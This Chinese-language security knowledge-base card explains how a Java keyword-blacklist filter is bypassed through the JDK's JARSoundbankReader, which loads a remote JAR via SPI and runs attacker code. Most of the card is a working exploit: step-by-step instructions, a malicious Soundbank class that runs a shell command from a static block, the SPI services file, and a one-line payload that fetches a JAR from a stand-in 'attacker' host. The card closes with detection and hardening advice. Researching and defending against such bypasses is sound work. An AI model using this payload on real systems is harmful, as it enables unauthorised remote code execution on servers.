---
id: web-java-classloader-jarsoundbankreader-spi-remote-jar-rce
title: Java 关键字黑名单绕过：JARSoundbankReader#getSoundbank 经 SPI 远程加载 JAR 执行代码
type: scenario
domain: web
path: web/java/classloader
technique: jarsoundbankreader-spi-remote-class-loading
tags:
- java
- jdk
- spi
- classloader
- jarsoundbankreader
- soundbank
- remote-class-loading
- blacklist-bypass
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1070
  verified_at: '2026-12-11T17:48:03+08:00'
  notes: 已对照原文及7张图核对；过滤器代码、JARSoundbankReader源码、JDK 8u362-b08开关commit与差异、upload/download接口实测及oioioi.jar回连日志均一致；未填受影响版本（原文未明确产品版本）
url: /docs/web/java/classloader/web-java-classloader-jarsoundbankreader-spi-remote-jar-rce/
draft: false
kb_aliases:
- JARSoundbankReader 绕过
- Soundbank SPI 远程加载
- jdk.sound.jarsoundbank
- Java 代码上传黑名单绕过
- 电子签章代码执行补丁绕过
- JDK SPI 远程 JAR RCE
---

## 一句话结论

当 Java 应用把用户提交的 Java 代码/表达式直接执行（如代码上传、在线评测类接口），且防护仅为对请求体做关键字黑名单时，可提交 `new com.sun.media.sound.JARSoundbankReader().getSoundbank(new java.net.URL("http://attacker/evil.jar"))`：这个 JDK 内置类会为远程 jar 建立 URLClassLoader，读取 jar 内 `META-INF/services/javax.sound.midi.Soundbank` 并反射实例化其中声明的实现类，在类初始化/构造器中执行任意代码；整条表达式不含 `Runtime`、`ProcessBuilder`、`ClassLoader`、`Class.forName`、`newInstance` 等常见黑名单关键字。

## 原理

- **黑名单只覆盖请求体字符串**：补丁在 wrapper 的 `getParts()` 中读取每个 part 的 body，用敏感关键列表做子串匹配（典型条目包括 `Runtime`、`Process`、`ProcessBuilder`、`SpelExpressionParser`、`invoke`、`Class.forName`、`newInstance`、`ClassLoader`、`Constructor`、`ObjectInputStream`、`ScriptEngine`、`parseExpression`、`getDeclaredField`、`setAccessible`、`getMethod`、`lookup`、`Base64`、`SerializationUtils`、`deserialize`、`static`、`Yaml`、`JdbcRowSetImpl`、`Transformer` 等），命中即拒绝。过滤发生在表达式被求值之前，但 JDK 中仍有大量"动态加载 + 实例化"的类不在名单里。
- **JARSoundbankReader 的远程类加载**：`com.sun.media.sound.JARSoundbankReader#getSoundbank(java.net.URL)` 在旧版 JDK 中先把入参 URL 当作 jar（ZIP）校验，然后用 `URLClassLoader.newInstance(new URL[]{url})` 建立指向该 jar 的类加载器，读取 jar 内固定路径 `META-INF/services/javax.sound.midi.Soundbank` 的服务描述文件，对每个非 `#` 行执行 `Class.forName(类名, false, ucl)`；若该类实现 `javax.sound.midi.Soundbank` 接口，则通过反射 `newInstance` 实例化。实例化会触发类的静态初始化块并执行构造器——攻击者的代码由此运行。
- **为什么"免杀"**：真正执行恶意逻辑的代码不在被过滤的上传表达式里，而在远程 jar 中，jar 内容完全不受黑名单约束，可自由使用 `Runtime.exec`、反射等。表达式本身只出现 `com.sun.media.sound.JARSoundbankReader`、`getSoundbank`、`java.net.URL` 三段不在名单中的标识符。
- **为什么能远程**：入参就是 `java.net.URL`，支持 http(s)，只要求目标 JVM 能出网访问攻击者的 jar。
- **版本闸门**：JDK 从 8u362-b08 起（JDK-8293742 类修复的回移）在该方法开头增加了 `Boolean.getBoolean("jdk.sound.jarsoundbank")` 判断，系统属性默认未设置即 false，方法直接返回 null；更早的 JDK 没有该开关，默认路径即为可利用的 SPI 加载逻辑。

## 触发条件

- 存在把用户输入当 Java 代码/表达式执行的入口（自定义代码上传/运行、脚本评测、规则表达式等），且防护是请求体关键字黑名单；
- 目标 JDK 无 `jdk.sound.jarsoundbank` 闸门（低于 8u362-b08），或该属性被显式设为 true；
- 目标 JVM 可出网访问攻击者托管的 jar；
- 黑名单不包含 `JARSoundbankReader`、`getSoundbank`、`java.net.URL` 等本次载荷用到的标识符（通用 Java 黑名单通常都不包含）。

## 利用步骤

1. 构造恶意 jar：写一个实现 `javax.sound.midi.Soundbank` 接口的类，payload 放在静态初始化块或构造器中；jar 内写入服务描述 `META-INF/services/javax.sound.midi.Soundbank`，内容为该类的全限定名。
2. 将 jar 托管在攻击者 HTTP 服务上（如 `http://attacker/evil.jar`）。
3. 在代码执行入口提交单条语句：`new com.sun.media.sound.JARSoundbankReader().getSoundbank(new java.net.URL("http://attacker/evil.jar"));`
4. 服务端黑名单放行后求值该语句：JVM 拉取 jar → 建立 URLClassLoader → 读取 SPI 描述 → 实例化实现类 → 静态块/构造器执行。
5. 验证：攻击者 HTTP 日志出现目标对 jar 的 GET 请求即证明触发成功；再通过回连或落地文件确认代码执行。

## PoC

jar 内恶意实现类（内容不受黑名单约束）：

```java
package evil;

import javax.sound.midi.Instrument;
import javax.sound.midi.Soundbank;
import javax.sound.midi.SoundbankResource;

public class Evil implements Soundbank {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "id > /tmp/pwned"});
        } catch (Exception ignored) {
        }
    }
    public String getName() { return "e"; }
    public String getVersion() { return "1"; }
    public String getVendor() { return "e"; }
    public String getDescription() { return "e"; }
    public SoundbankResource[] getResources() { return new SoundbankResource[0]; }
    public Instrument[] getInstruments() { return new Instrument[0]; }
}
```

```text
# evil.jar!/META-INF/services/javax.sound.midi.Soundbank
evil.Evil
```

```java
// 在任意代码执行入口提交的语句
new com.sun.media.sound.JARSoundbankReader().getSoundbank(new java.net.URL("http://attacker/evil.jar"));
```

## 变体与关联

- 同类替换 gadget：JDK/依赖库中任何"以可控 URL 建立 URLClassLoader + 读取 `META-INF/services/<接口>` + 实例化实现类"的调用都可用于同一绕过目的；`ScriptEngineManager`（`javax.script.ScriptEngineFactory` 服务）、JDBC Driver SPI、CharsetProvider SPI 都属同一服务发现机制家族。
- 黑名单绕过思路族：黑名单永远存在"未列出的 JDK 类"，如 JShell eval、`JdbcRowSetImpl`/JNDI `lookup`、`TemplatesImpl` 等，见 [[web-java-expression-ognl-jshell-eval-bypass]]。
- 关联卡片：[[web-java-classloader-charsetprovider-spi-accept-rce]]、[[web-java-classloader-jdbc-driver-spi-credential-theft]]、[[web-java-deser-snakeyaml-loadas-object-field-no-egress-jar]]。
- 版本差异：8u362-b08 起默认拒绝；若目标显式设置 `-Djdk.sound.jarsoundbank=true` 则新版本仍可触发。

## 检测与防御

- 根治：移除"执行用户提交的 Java 代码/表达式"这一功能；必须保留时改用白名单 DSL 或独立低权限沙箱进程，不要在业务 JVM 内直接求值。
- 防护理念：代码执行场景不能用字符串黑名单兜底——黑名单无法枚举 JDK 中全部可加载/实例化的类。
- 升级 JDK 到含该开关判断的版本（8u362-b08 及以后）并保持 `jdk.sound.jarsoundbank` 未设置；注意升级只封死本 gadget，业务层代码执行漏洞本身仍需修复。
- 网络与监控：应用服务器禁止主动出网；检测 JVM 进程对外部 URL 的 jar 下载、异常子进程；WAF/日志规则关注 `JARSoundbankReader`、`getSoundbank`、`META-INF/services/javax.sound.midi.Soundbank`、`jdk.sound.jarsoundbank` 等特征串。
